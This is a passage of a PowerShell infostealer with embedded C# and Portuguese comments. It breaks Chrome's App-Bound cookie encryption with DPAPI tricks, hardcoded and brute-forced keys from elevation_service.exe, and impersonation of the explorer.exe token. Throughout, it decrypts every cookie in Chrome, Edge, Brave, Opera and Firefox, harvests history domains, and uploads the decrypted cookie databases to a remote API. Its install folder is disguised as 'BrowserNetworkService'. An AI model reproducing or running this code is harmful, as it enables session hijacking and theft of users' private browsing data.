        if ($b64AppKey) {
            try {
                $rawAppKey = [Convert]::FromBase64String($b64AppKey)
                if ($rawAppKey.Length -gt 4 -and
                    [Text.Encoding]::ASCII.GetString($rawAppKey, 0, 4) -eq "APPB") {
                    $appBlob = $rawAppKey[4..($rawAppKey.Length - 1)]
                    $step1 = $null
                    $v20method = ""
                    $clsid = Find-ElevatorClsid -Browser $Browser
                    if ($clsid) {
                        $step1 = [ElevatorHelper]::Decrypt($clsid, $appBlob)
                        if ($step1 -and $step1.Length -gt 0) { $v20method = "IElevator" }
                    }
                    if (-not $step1 -or $step1.Length -eq 0) {
                        try {
                            $step1 = [DpapiHelper]::UnprotectAsSystem($appBlob)
                        } catch {
                            try { $step1 = [System.Security.Cryptography.ProtectedData]::Unprotect($appBlob, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser) }
                            catch {
                                try { $step1 = [System.Security.Cryptography.ProtectedData]::Unprotect($appBlob, $null, [System.Security.Cryptography.DataProtectionScope]::LocalMachine) }
                                catch { $step1 = $null }
                            }
                        }
                        if ($step1 -and $step1.Length -gt 0) { $v20method = "DPAPI-SYSTEM" }
                    }
                    if ($step1 -and $step1.Length -gt 20) {
                        # Dump hex pra diagnostico (confirmou que step1 e' DPAPI blob
                        # user-level: head = 01000000 d08c9ddf 0115 d111 8c7a 00c0...
                        # dwVersion=1 + MS DPAPI Provider GUID. Nao e length-prefixed).
                        $hexHead = -join ($step1[0..([Math]::Min(15, $step1.Length - 1))] | ForEach-Object { $_.ToString('x2') })
                        # Chrome 127+ Elevator::EncryptData encadeia DUAS camadas DPAPI:
                        #   outer = CryptProtectData(SYSTEM, inner_blob)
                        #   inner_blob = CryptProtectData(USER, payload)
                        # Nosso step1 (apos DPAPI-SYSTEM unwrap) e' o inner_blob,
                        # outro DPAPI blob que precisa ser desembrulhado impersonando
                        # explorer.exe (contexto do usuario lidia).
                        $inner = [DpapiHelper]::UnprotectAsUser($step1)
                        if (-not $inner) {
                            Log "  v20: DPAPI-User falhou em step1 ($Browser, step1Len=$($step1.Length), head=$hexHead)"
                        } elseif ($inner.Length -eq 32) {
                            # Edge / Chrome <127: payload e' a chave AES-256-GCM crua
                            $keys.v20 = ,$inner
                            Log "  v20 key via DPAPI-User direto 32b ($Browser, hash32=$((-join ($inner[0..3] | ForEach-Object { $_.ToString('x2') }))).)"
                        } elseif ($inner.Length -eq 61) {
                            # Chrome 127+ stable: payload e' envelope AES-GCM
                            #   [1 byte flag][12 nonce][32 ciphertext][16 tag]
                            # Decriptado com chave AES-256-GCM hardcoded no
                            # elevation_service.exe. Vai precisar re-extrair se o
                            # Google rodar essa chave em release futuro.
                            $nonce = New-Object byte[] 12
                            [Array]::Copy($inner, 1, $nonce, 0, 12)
                            $ct = New-Object byte[] 32
                            [Array]::Copy($inner, 13, $ct, 0, 32)
                            $tag = New-Object byte[] 16
                            [Array]::Copy($inner, 45, $tag, 0, 16)
                            $hardKey = [AesGcmHelper]::HexToBytes("b31c6e241ac846728da9c1fac4936651cffb944d143ab816276bcc6da0284787")
                            $k = [AesGcmHelper]::Decrypt($hardKey, $nonce, $ct, $tag)
                            if ($k -and $k.Length -eq 32) {
                                $keys.v20 = ,$k
                                Log "  v20 key via envelope AES-GCM Chrome 127+ ($Browser, hash32=$((-join ($k[0..3] | ForEach-Object { $_.ToString('x2') }))).)"
                            } else {
                                $innerHex = -join ($inner[0..15] | ForEach-Object { $_.ToString('x2') })
                                Log "  v20: AES-GCM hardcoded falhou -- chave do elevator rotacionou? ($Browser, inner16=$innerHex)"
                            }
                        } else {
                            # Chrome 156+ / formato length-prefix do Chromium apos DPAPI-User:
                            # [u32 val_len][val_data bytes][u32 key_data_len][key_data bytes]
                            # val_data = [1 byte protLevel] + exe path
                            # key_data = chave crua (32b) ou envelope AES-GCM
                            $valLen = [BitConverter]::ToUInt32($inner, 0)
                            $keyOff = 4 + [int]$valLen
                            if ($keyOff + 4 -le $inner.Length) {
                                $keyDataLen = [BitConverter]::ToUInt32($inner, $keyOff)
                                $keyStart = $keyOff + 4
                                if ($keyStart + [int]$keyDataLen -le $inner.Length) {
                                    $keyData = New-Object byte[] $keyDataLen
                                    [Array]::Copy($inner, $keyStart, $keyData, 0, $keyDataLen)
                                    $remain = $inner.Length - $keyStart - [int]$keyDataLen
                                    $kdHex = -join ($keyData[0..([Math]::Min(15, $keyData.Length - 1))] | ForEach-Object { $_.ToString('x2') })
                                    Log "  v20: LP parsed valLen=$valLen keyDataLen=$keyDataLen remain=$remain ($Browser, keyHead=$kdHex)"
                                    if ($keyDataLen -eq 32) {
                                        $keys.v20 = ,$keyData
                                        Log "  v20 key via LP raw 32b ($Browser)"
                                    } elseif ($keyDataLen -eq 93 -and $keyData[0] -eq 0x03) {
                                        # Flag=3 (Chrome 137+): [1 flag][32 encrypted_aes_key][12 nonce][32 ct][16 tag]
                                        # Decripta encrypted_aes_key via NCrypt CNG "Google Chromekey1",
                                        # XOR com chave estatica do elevation_service.exe,
                                        # depois AES-GCM com nonce/ct/tag pra obter a master key.
                                        $encAesKey = New-Object byte[] 32
                                        [Array]::Copy($keyData, 1, $encAesKey, 0, 32)
                                        $gcmNonce = New-Object byte[] 12
                                        [Array]::Copy($keyData, 33, $gcmNonce, 0, 12)
                                        $gcmCt = New-Object byte[] 32
                                        [Array]::Copy($keyData, 45, $gcmCt, 0, 32)
                                        $gcmTag = New-Object byte[] 16
                                        [Array]::Copy($keyData, 77, $gcmTag, 0, 16)
                                        $encHex = -join ($encAesKey[0..7] | ForEach-Object { $_.ToString('x2') })
                                        Log "  v20: flag=3 encAesKey8=$encHex ($Browser)"
                                        $decAesKey = [NCryptHelper]::Decrypt("Google Chromekey1", $encAesKey)
                                        if ($decAesKey -and $decAesKey.Length -gt 0) {
                                            $decHex = -join ($decAesKey | ForEach-Object { $_.ToString('x2') })
                                            Log "  v20: flag3 NCrypt OK decLen=$($decAesKey.Length) decHex=$decHex ($Browser)"
                                            $f3found = $false
                                            # Tentar XOR keys conhecidos de varias versoes do Chrome
                                            $xorCandidates = @(
                                                "CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390",
                                                "B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787",
                                                "E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660"
                                            )
                                            foreach ($xorHex in $xorCandidates) {
                                                $xorKey = [AesGcmHelper]::HexToBytes($xorHex)
                                                $finalKey = New-Object byte[] 32
                                                for ($xi = 0; $xi -lt 32; $xi++) { $finalKey[$xi] = $decAesKey[$xi] -bxor $xorKey[$xi] }
                                                $k = [AesGcmHelper]::Decrypt($finalKey, $gcmNonce, $gcmCt, $gcmTag)
                                                if ($k -and $k.Length -eq 32) {
                                                    $keys.v20 = ,$k
                                                    Log "  v20 key via flag3 NCrypt+XOR($($xorHex.Substring(0,8)))+AES-GCM ($Browser)"
                                                    $f3found = $true
                                                    break
                                                }
                                            }
                                            # Sem XOR (NCrypt result direto como chave)
                                            if (-not $f3found) {
                                                $k = [AesGcmHelper]::Decrypt($decAesKey, $gcmNonce, $gcmCt, $gcmTag)
                                                if ($k -and $k.Length -eq 32) {
                                                    $keys.v20 = ,$k
                                                    Log "  v20 key via flag3 NCrypt-direto (sem XOR) ($Browser)"
                                                    $f3found = $true
                                                }
                                            }
                                            # Brute-force em C#: buscar XOR key no elevation_service.exe
                                            if (-not $f3found) {
                                                $elvPaths = @(Get-ChildItem "C:\Program Files\Google\Chrome\Application" -Filter "elevation_service.exe" -Recurse -ErrorAction SilentlyContinue | Select-Object -ExpandProperty FullName)
                                                if ($elvPaths.Count -gt 0) {
                                                    $elvBytes = [System.IO.File]::ReadAllBytes($elvPaths[0])
                                                    Log "  v20: flag3 brute-force XOR em $($elvPaths[0]) ($($elvBytes.Length) bytes)"
                                                    $bfOff = [AesGcmHelper]::FindXorKeyOffset($elvBytes, $decAesKey, $gcmNonce, $gcmCt, $gcmTag)
                                                    if ($bfOff -ge 0) {
                                                        $xorFound = New-Object byte[] 32
                                                        [Array]::Copy($elvBytes, $bfOff, $xorFound, 0, 32)
                                                        $xorHexF = -join ($xorFound | ForEach-Object { $_.ToString('x2') })
                                                        $finalKey = New-Object byte[] 32
                                                        for ($xi = 0; $xi -lt 32; $xi++) { $finalKey[$xi] = $decAesKey[$xi] -bxor $xorFound[$xi] }
                                                        $k = [AesGcmHelper]::Decrypt($finalKey, $gcmNonce, $gcmCt, $gcmTag)
                                                        if ($k -and $k.Length -eq 32) {
                                                            $keys.v20 = ,$k
                                                            Log "  v20 key via flag3 brute-XOR offset=0x$($bfOff.ToString('x')) xor=$xorHexF ($Browser)"
                                                            $f3found = $true
                                                        }
                                                    } else {
                                                        Log "  v20: flag3 brute-force sem resultado ($Browser, binLen=$($elvBytes.Length))"
                                                    }
                                                } else {
                                                    Log "  v20: flag3 elevation_service.exe nao encontrado ($Browser)"
                                                }
                                            }
                                            # ChaCha20_Poly1305 para hosts nao domain-joined (ref: SpecterOps)
                                            if (-not $f3found) {
                                                $chachaCandidates = @(
                                                    "E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660",
                                                    "B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787",
                                                    "CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390"
                                                )
                                                foreach ($ccHex in $chachaCandidates) {
                                                    $ccKey = [AesGcmHelper]::HexToBytes($ccHex)
                                                    $k = [ChaChaHelper]::Decrypt($ccKey, $gcmNonce, $gcmCt, $gcmTag)
                                                    if ($k -and $k.Length -eq 32) {
                                                        $keys.v20 = ,$k
                                                        Log "  v20 key via flag3 ChaCha20($($ccHex.Substring(0,8))) ($Browser)"
                                                        $f3found = $true
                                                        break
                                                    }
                                                }
                                            }
                                            # Brute-force ChaCha20 no elevation_service.exe
                                            if (-not $f3found -and $elvBytes) {
                                                Log "  v20: flag3 brute-force ChaCha20 em elevation_service.exe ($($elvBytes.Length) bytes)"
                                                $ccOff = [ChaChaHelper]::FindKeyOffset($elvBytes, $gcmNonce, $gcmCt, $gcmTag)
                                                if ($ccOff -ge 0) {
                                                    $ccFound = New-Object byte[] 32
                                                    [Array]::Copy($elvBytes, $ccOff, $ccFound, 0, 32)
                                                    $ccHexF = -join ($ccFound | ForEach-Object { $_.ToString('x2') })
                                                    $k = [ChaChaHelper]::Decrypt($ccFound, $gcmNonce, $gcmCt, $gcmTag)
                                                    if ($k -and $k.Length -eq 32) {
                                                        $keys.v20 = ,$k
                                                        Log "  v20 key via flag3 brute-ChaCha20 offset=0x$($ccOff.ToString('x')) key=$ccHexF ($Browser)"
                                                        $f3found = $true
                                                    }
                                                } else {
                                                    Log "  v20: flag3 ChaCha20 brute-force sem resultado ($Browser)"
                                                }
                                            }
                                            # Tentativa direta: chaves conhecidas como AES-GCM sem NCrypt/XOR
                                            if (-not $f3found) {
                                                foreach ($dkHex in @("E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660","B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787")) {
                                                    $dk = [AesGcmHelper]::HexToBytes($dkHex)
                                                    $k = [AesGcmHelper]::Decrypt($dk, $gcmNonce, $gcmCt, $gcmTag)
                                                    if ($k -and $k.Length -eq 32) {
                                                        $keys.v20 = ,$k
                                                        Log "  v20 key via flag3 AES-GCM-direto($($dkHex.Substring(0,8))) ($Browser)"
                                                        $f3found = $true
                                                        break
                                                    }
                                                }
                                            }
                                        } else {
                                            Log "  v20: flag3 NCrypt falhou - chave 'Google Chromekey1' inacessivel ($Browser)"
                                        }
                                    } elseif ($keyDataLen -eq 61 -and $keyData[0] -eq 0x01) {
                                        # Flag=1 (Chrome 127-129): [1 flag][12 nonce][32 ct][16 tag]
                                        $envNonce = New-Object byte[] 12
                                        [Array]::Copy($keyData, 1, $envNonce, 0, 12)
                                        $envCt = New-Object byte[] 32
                                        [Array]::Copy($keyData, 13, $envCt, 0, 32)
                                        $envTag = New-Object byte[] 16
                                        [Array]::Copy($keyData, 45, $envTag, 0, 16)
                                        $hardKey = [AesGcmHelper]::HexToBytes("b31c6e241ac846728da9c1fac4936651cffb944d143ab816276bcc6da0284787")
                                        $k = [AesGcmHelper]::Decrypt($hardKey, $envNonce, $envCt, $envTag)
                                        if ($k -and $k.Length -eq 32) {
                                            $keys.v20 = ,$k
                                            Log "  v20 key via flag1 AES-GCM 61b ($Browser)"
                                        } else {
                                            Log "  v20: flag1 AES-GCM falhou ($Browser)"
                                        }
                                    } else {
                                        Log "  v20: LP keyData inesperado len=$keyDataLen flag=$($keyData[0]) ($Browser, head=$kdHex)"
                                    }
                                } else {
                                    Log "  v20: inner overflow ($Browser, len=$($inner.Length) keyStart=$keyStart keyDataLen=$keyDataLen)"
                                }
                            } else {
                                $innerHex = -join ($inner[0..([Math]::Min(15, $inner.Length - 1))] | ForEach-Object { $_.ToString('x2') })
                                Log "  v20: inner curto para LP ($Browser, len=$($inner.Length), head=$innerHex)"
                            }
                        }
                        if (-not $keys.v20) {
                            Log "  v20 key: $v20method step1Len=$($step1.Length) head=$hexHead"
                        }
                    } else {
                        Log "  v20 key: IElevator e DPAPI-SYSTEM falharam ($Browser)"
                    }
                }
            } catch {
                Log "  Aviso: excecao v20 key ($Browser) - $($_.Exception.Message)"
            }
        }
    } catch {
        Log "Aviso: falha ao ler Local State de $LocalStatePath - $($_.Exception.Message)"
    }
    return $keys
}

function Decrypt-ChromiumCookie {
    param([byte[]]$EncryptedValue, [hashtable]$MasterKeys)
    if (-not $EncryptedValue -or $EncryptedValue.Length -lt 4) { return $null }
    $prefix = [Text.Encoding]::ASCII.GetString($EncryptedValue, 0, 3)

    if ($prefix -eq "v20" -or $prefix -eq "v10") {
        $key = if ($prefix -eq "v20" -and $MasterKeys.v20) { $MasterKeys.v20 }
               elseif ($MasterKeys.v10) { $MasterKeys.v10 }
               else { $null }
        if (-not $key -or $EncryptedValue.Length -lt 31) { return $null }
        $nonce = $EncryptedValue[3..14]
        $cipherLen = $EncryptedValue.Length - 3 - 12 - 16
        if ($cipherLen -le 0) { return $null }
        $ciphertext = $EncryptedValue[15..(15 + $cipherLen - 1)]
        $tag = $EncryptedValue[($EncryptedValue.Length - 16)..($EncryptedValue.Length - 1)]
        try {
            $plain = [AesGcmHelper]::Decrypt($key, $nonce, $ciphertext, $tag)
            if ($plain) {
                # v20 cookies tem 32 bytes de prefixo domain-binding no plaintext
                if ($prefix -eq "v20" -and $plain.Length -gt 32) {
                    return [Text.Encoding]::UTF8.GetString($plain, 32, $plain.Length - 32)
                }
                return [Text.Encoding]::UTF8.GetString($plain)
            }
        } catch { }
        # Se v20 falhou com v20 key, tentar com v10 key como fallback
        if ($prefix -eq "v20" -and $MasterKeys.v20 -and $MasterKeys.v10) {
            try {
                $plain = [AesGcmHelper]::Decrypt($MasterKeys.v10, $nonce, $ciphertext, $tag)
                if ($plain) {
                    if ($plain.Length -gt 32) {
                        return [Text.Encoding]::UTF8.GetString($plain, 32, $plain.Length - 32)
                    }
                    return [Text.Encoding]::UTF8.GetString($plain)
                }
            } catch { }
        }
        return $null
    } else {
        try {
            $plain = [DpapiHelper]::UnprotectAsUser($EncryptedValue)
            if ($plain) { return [Text.Encoding]::UTF8.GetString($plain) }
        } catch { return $null }
    }
    return $null
}

function Decrypt-CookieDatabase {
    param(
        [string]$TempDbPath,
        [hashtable]$MasterKeys,
        [string]$Browser
    )
    $result = & $sqlite3 $TempDbPath ".mode json" `
        "SELECT rowid, hex(encrypted_value) as enc_hex FROM cookies WHERE length(encrypted_value) > 0" 2>&1
    if ($LASTEXITCODE -ne 0) { return 0 }
    $json = $result | Out-String
    if (-not $json.Trim()) { return 0 }
    try { $rows = $json | ConvertFrom-Json } catch { return 0 }
    if (-not $rows -or $rows.Count -eq 0) { return 0 }

    $hasV10 = [bool]$MasterKeys.v10; $hasV20 = [bool]$MasterKeys.v20
    Log "Decrypt-CookieDatabase: $($rows.Count) rows, v10=$hasV10, v20=$hasV20"
    $updates = New-Object System.Collections.ArrayList
    $failCount = 0
    foreach ($row in $rows) {
        if (-not $row.enc_hex) { continue }
        $encBytes = [AesGcmHelper]::HexToBytes($row.enc_hex)
        if (-not $encBytes -or $encBytes.Length -eq 0) { continue }
        $plain = Decrypt-ChromiumCookie -EncryptedValue $encBytes -MasterKeys $MasterKeys
        if ($plain) {
            $escaped = $plain -replace "'", "''"
            [void]$updates.Add("UPDATE cookies SET value='$escaped', encrypted_value=X'' WHERE rowid=$($row.rowid);")
        } else {
            $failCount++
            if ($failCount -le 3) {
                $pfx = if ($encBytes.Length -ge 3) { [Text.Encoding]::ASCII.GetString($encBytes, 0, 3) } else { "?" }
                Log "Decrypt-CookieDatabase: falha row=$($row.rowid) prefix=$pfx encLen=$($encBytes.Length)"
            }
        }
    }
    if ($failCount -gt 3) { Log "Decrypt-CookieDatabase: ... e mais $($failCount - 3) falhas" }

    if ($updates.Count -eq 0) { return 0 }

    $sqlFile = Join-Path $env:TEMP ("decrypt-" + [Guid]::NewGuid().ToString("N") + ".sql")
    try {
        $sb = New-Object System.Text.StringBuilder
        [void]$sb.AppendLine("BEGIN TRANSACTION;")
        foreach ($u in $updates) { [void]$sb.AppendLine($u) }
        [void]$sb.AppendLine("COMMIT;")
        [void]$sb.AppendLine("PRAGMA wal_checkpoint(TRUNCATE);")
        $utf8 = New-Object System.Text.UTF8Encoding($false)
        [IO.File]::WriteAllText($sqlFile, $sb.ToString(), $utf8)
        $fwd = $sqlFile -replace '\\', '/'
        & $sqlite3 $TempDbPath ".read `"$fwd`"" 2>&1 | Out-Null
        return $updates.Count
    } catch {
        Log "Decrypt-CookieDatabase: erro SQL - $($_.Exception.Message)"
        return 0
    } finally {
        Remove-Item $sqlFile -Force -ErrorAction SilentlyContinue
    }
}

$userProfiles = Get-UserProfiles

$allDbs = @()
$allDbs += Get-FirefoxCookieDbs -Profiles $userProfiles

foreach ($up in $userProfiles) {
    $chromiumBases = @{
        "chrome"  = (Join-Path $up.local   "Google\Chrome\User Data")
        "edge"    = (Join-Path $up.local   "Microsoft\Edge\User Data")
        "brave"   = (Join-Path $up.local   "BraveSoftware\Brave-Browser\User Data")
        "opera"   = (Join-Path $up.roaming "Opera Software\Opera Stable")
        "operagx" = (Join-Path $up.roaming "Opera Software\Opera GX Stable")
    }
    foreach ($entry in $chromiumBases.GetEnumerator()) {
        $allDbs += Get-ChromiumCookieDbs -Browser $entry.Key -BaseDir $entry.Value -ProfileUser $up.user
    }
}

if ($allDbs.Count -eq 0) {
    Log "Nenhum banco de cookies encontrado em nenhum navegador"
    Remove-VssSnapshot
    exit 0
}

# === 1. Domain Discovery: extrair dominios unicos de todos os navegadores ===

$allDomains = @{}
$cookieDomains = @{}
foreach ($db in $allDbs) {
    try {
        if ($db.browser -eq "firefox") {
            $rows = Invoke-SqliteQuery -DbPath $db.path -Query "SELECT DISTINCT host FROM moz_cookies"
            if ($rows) {
                foreach ($r in $rows) {
                    $h = $r.host -replace '^\.',''
                    if ($h) { $allDomains[$h] = $db.browser; $cookieDomains[$h] = $true }
                }
            }
        } else {
            $rows = Invoke-SqliteQuery -DbPath $db.path -Query "SELECT DISTINCT host_key FROM cookies"
            if ($rows) {
                foreach ($r in $rows) {
                    $h = $r.host_key -replace '^\.',''
                    if ($h) { $allDomains[$h] = $db.browser; $cookieDomains[$h] = $true }
                }
            }
        }
    } catch {
        Log "Aviso: falha ao ler dominios de $($db.browser)/$($db.profile) - $($_.Exception.Message)"
    }
}

# 1a. Tambem descobrir dominios via History (pega sites que so usam session cookies)
foreach ($db in $allDbs) {
    try {
        $histPath = $null
        if ($db.browser -eq "firefox") {
            $profileDir = Split-Path $db.path
            $histPath = Join-Path $profileDir "places.sqlite"
        } else {
            $cookieDir = Split-Path $db.path
            $profileDir = Split-Path $cookieDir
            if ($cookieDir -match '\\Network$') {
                $profileDir = Split-Path $cookieDir
            } else {
                $profileDir = $cookieDir
            }
            $histPath = Join-Path $profileDir "History"
        }
        if (-not $histPath -or -not (Test-Path $histPath)) { continue }

        if ($db.browser -eq "firefox") {
            $rows = Invoke-SqliteQuery -DbPath $histPath -Query "SELECT DISTINCT rev_host FROM moz_places WHERE rev_host <> '' LIMIT 500"
            if ($rows) {
                foreach ($r in $rows) {
                    $rev = $r.rev_host -replace '\.$', ''
                    if ($rev) {
                        $chars = $rev.ToCharArray(); [Array]::Reverse($chars)
                        $h = [string]::new($chars)
                        if ($h -and -not $allDomains.ContainsKey($h)) { $allDomains[$h] = $db.browser }
                    }
                }
            }
        } else {
            $rows = Invoke-SqliteQuery -DbPath $histPath -Query "SELECT DISTINCT url FROM urls WHERE url LIKE 'http%' LIMIT 500"
            if ($rows) {
                foreach ($r in $rows) {
                    try {
                        $uri = [Uri]$r.url
                        $h = $uri.Host
                        if ($h -and -not $allDomains.ContainsKey($h)) { $allDomains[$h] = $db.browser }
                    } catch {}
                }
            }
        }
    } catch {
        Log "Aviso: falha ao ler historico de $($db.browser)/$($db.profile) - $($_.Exception.Message)"
    }
}

if ($allDomains.Count -gt 0) {
    $domainList = @($allDomains.Keys | Sort-Object)
    $body = @{
        device_identifier = $DeviceIdentifier
        domains           = $domainList
    } | ConvertTo-Json -Compress -Depth 5
    try {
        Invoke-RestMethod -Uri "$ApiBase/api/cookies/domains-seen/" -Method POST `
            -Body $body -ContentType "application/json" -Headers $headers -TimeoutSec 30 | Out-Null
        Log "Domain discovery: $($domainList.Count) dominios enviados"
    } catch {
        Log "Aviso: falha ao enviar dominios - $($_.Exception.Message)"
    }
}

# === 1b. Upload do banco SQLite bruto de cada navegador/perfil ===
#
# Sobe o arquivo Cookies inteiro (todos os dominios, nao so a whitelist) pro
# backend, que guarda uma copia por (aparelho, navegador/perfil) e sobrescreve
# a cada ciclo. Roda ANTES do early-exit da whitelist de proposito: o backup do
# banco nao depende de ter dominio liberado. Pula o upload quando o arquivo nao
# mudou desde o ultimo ciclo (compara SHA256) pra nao gastar banda a toa.

$hashStateFile = Join-Path $installDir "cookie-db-hashes-v11.json"
$dbHashes = @{}
if (Test-Path $hashStateFile) {
    try {
        $loaded = Get-Content $hashStateFile -Raw | ConvertFrom-Json
        foreach ($p in $loaded.PSObject.Properties) { $dbHashes[$p.Name] = $p.Value }
    } catch { }
}

function Get-DbLabel {
    param($Db)
    $raw = "$($Db.browser)_$($Db.profile)"
    $label = $raw -replace '[^A-Za-z0-9._-]', '_'
    if ($label.Length -gt 120) { $label = $label.Substring(0, 120) }
    return $label
}

function Send-CookieDbFile {
    param([string]$Uri, [string]$Token, [hashtable]$Fields, [string]$FilePath, [string]$FileName)
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    Add-Type -AssemblyName System.Net.Http
    $client = New-Object System.Net.Http.HttpClient
    $client.Timeout = [TimeSpan]::FromSeconds(60)
    $content = $null
    try {
        $client.DefaultRequestHeaders.Authorization = `
            New-Object System.Net.Http.Headers.AuthenticationHeaderValue("Bearer", $Token)
        $content = New-Object System.Net.Http.MultipartFormDataContent
        foreach ($k in $Fields.Keys) {
            $content.Add((New-Object System.Net.Http.StringContent([string]$Fields[$k])), $k)
        }
        $fileBytes = [System.IO.File]::ReadAllBytes($FilePath)
        $fileContent = New-Object System.Net.Http.ByteArrayContent(,$fileBytes)
        $content.Add($fileContent, "file", $FileName)
        $resp = $client.PostAsync($Uri, $content).Result
        return $resp.IsSuccessStatusCode
    } finally {
        if ($content) { $content.Dispose() }
        $client.Dispose()
    }
}

$dbUploadUri = "$ApiBase/api/cookies/db-upload/"
$dbsSent = 0
foreach ($db in $allDbs) {
    $label = Get-DbLabel -Db $db
    $tmpDb = Join-Path $env:TEMP ("cookiedb-" + [Guid]::NewGuid().ToString("N") + ".db")
    try {
        if (-not (Copy-FileAnyLock -Src $db.path -Dest $tmpDb)) {
            Log "Upload: nao foi possivel copiar banco $label"
            continue
        }
        $walSrc = "$($db.path)-wal"
        $shmSrc = "$($db.path)-shm"
        if (Test-Path $walSrc) { [void](Copy-FileAnyLock -Src $walSrc -Dest "$tmpDb-wal") }
        if (Test-Path $shmSrc) { [void](Copy-FileAnyLock -Src $shmSrc -Dest "$tmpDb-shm") }
        & $sqlite3 $tmpDb "PRAGMA wal_checkpoint(TRUNCATE);" 2>&1 | Out-Null
        $hash = (Get-FileHash $tmpDb -Algorithm SHA256).Hash
        if ($dbHashes[$label] -eq $hash) { continue }
        if ($db.browser -ne "firefox" -and $db.localState) {
            try {
                $masterKeys = Get-ChromiumMasterKeys -LocalStatePath $db.localState -Browser $db.browser
                $nDec = Decrypt-CookieDatabase -TempDbPath $tmpDb -MasterKeys $masterKeys -Browser $db.browser
                if ($nDec -gt 0) { Log "Upload: $nDec cookies decriptados em $label" }
            } catch {
                Log "Upload: falha ao decriptar $label - $($_.Exception.Message)"
            }
        }
        $fields = @{
            device_identifier = $DeviceIdentifier
            label             = $label
            original_path     = $db.path
        }
        if (Send-CookieDbFile -Uri $dbUploadUri -Token $accessToken -Fields $fields -FilePath $tmpDb -FileName "$label.sqlite") {
            $dbHashes[$label] = $hash
            $dbsSent++
        } else {
            Log "Upload: backend recusou banco $label"
        }
    } catch {
        Log "Upload: falha no banco $label - $($_.Exception.Message)"
    } finally {
        Remove-Item $tmpDb, "$tmpDb-wal", "$tmpDb-shm", "$tmpDb-journal" -Force -ErrorAction SilentlyContinue
    }
}
if ($dbsSent -gt 0) {
    Log "Upload: $dbsSent banco(s) SQLite enviado(s)"
    try { $dbHashes | ConvertTo-Json -Compress | Set-Content $hashStateFile -Encoding UTF8 } catch { }
}

# === 2. CDP + SQLite: capturar cookies de TODOS os navegadores/perfis ===
#
# Para cada navegador Chromium (Chrome, Edge): lanca headless com
# --profile-directory para cada perfil encontrado, extrai via Storage.getCookies.
# Para Firefox: le cookies.sqlite direto (valores em plaintext).

$cdpPort = 9334
$allCapturedItems = [System.Collections.ArrayList]::new()

if (-not ('CdpLauncher' -as [type])) {
try {
    Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
using System.Diagnostics;
public static class CdpLauncher {
    [DllImport("advapi32.dll", SetLastError=true)]
    static extern bool OpenProcessToken(IntPtr h, uint access, out IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)]
    static extern bool DuplicateTokenEx(IntPtr existing, uint access, IntPtr attr, int impLevel, int tokType, out IntPtr dup);
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    static extern bool CreateProcessAsUser(IntPtr hToken, string app, string cmd, IntPtr pa, IntPtr ta, bool inherit, uint flags, IntPtr env, string dir, ref STARTUPINFO si, out PROCESS_INFORMATION pi);
    [DllImport("kernel32.dll")] static extern bool CloseHandle(IntPtr h);
    [DllImport("userenv.dll", SetLastError=true)]
    static extern bool CreateEnvironmentBlock(out IntPtr env, IntPtr tok, bool inherit);
    [DllImport("userenv.dll")] static extern bool DestroyEnvironmentBlock(IntPtr env);
    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)]
    struct STARTUPINFO { public int cb; public string r1; public string desktop; public string title; public int x,y,w,h,xc,yc,fa,flags; public short sw,r2; public IntPtr r3,si,so,se; }
    [StructLayout(LayoutKind.Sequential)]
    struct PROCESS_INFORMATION { public IntPtr hProc,hThread; public int pid,tid; }
    public static int LaunchAsUser(string cmdLine) {
        var procs = Process.GetProcessesByName("explorer");
        if (procs.Length == 0) return -1;
        IntPtr tok, dup;
        if (!OpenProcessToken(procs[0].Handle, 0x000E, out tok)) return -2;
        if (!DuplicateTokenEx(tok, 0x02000000, IntPtr.Zero, 2, 1, out dup)) { CloseHandle(tok); return -3; }
        CloseHandle(tok);
        IntPtr env; CreateEnvironmentBlock(out env, dup, false);
        var si = new STARTUPINFO(); si.cb = Marshal.SizeOf(typeof(STARTUPINFO));
        si.flags = 1; si.sw = 0;
        PROCESS_INFORMATION pi;
        bool ok = CreateProcessAsUser(dup, null, cmdLine, IntPtr.Zero, IntPtr.Zero, false, 0x00000410, env, null, ref si, out pi);
        if (env != IntPtr.Zero) DestroyEnvironmentBlock(env);
        CloseHandle(dup);
        if (!ok) return -1000 - Marshal.GetLastWin32Error();
        int pid = pi.pid;
        CloseHandle(pi.hProc); CloseHandle(pi.hThread);
        return pid;
    }
}
"@
} catch {
    if ($_.Exception.Message -notmatch 'already exists|já existe') { throw }
}
}

function Invoke-CdpGetCookies {
    param([string]$BrowserBin, [string]$ProcessName, [string]$ProfileDir, [string[]]$DomainList, [string]$UserDataDir)
    $tmpDir = $null
    try {
        try {
            $portProc = Get-NetTCPConnection -LocalPort $cdpPort -ErrorAction SilentlyContinue | Where-Object { $_.State -eq 'Listen' }
            foreach ($pp in $portProc) {
                if ($pp.OwningProcess -gt 0) {
                    try { & taskkill /F /T /PID $pp.OwningProcess 2>$null } catch {}
                }
            }
            if ($portProc) { Start-Sleep 1 }
        } catch {}
        $cdpTmpBase = "C:\ProgramData\BrowserNetworkService\cdp_tmp"
        if (-not (Test-Path $cdpTmpBase)) { New-Item -ItemType Directory -Path $cdpTmpBase -Force | Out-Null }
        $tmpDir = Join-Path $cdpTmpBase "cdp_$(Get-Random)"
        $tmpProfile = Join-Path $tmpDir $ProfileDir
        New-Item -ItemType Directory -Path $tmpProfile -Force | Out-Null
        if ($UserDataDir) {
            $srcCookies = Join-Path $UserDataDir "$ProfileDir\Network\Cookies"
            if (-not (Test-Path $srcCookies)) { $srcCookies = Join-Path $UserDataDir "$ProfileDir\Cookies" }
            $dstNetDir = Join-Path $tmpProfile "Network"
            New-Item -ItemType Directory -Path $dstNetDir -Force | Out-Null
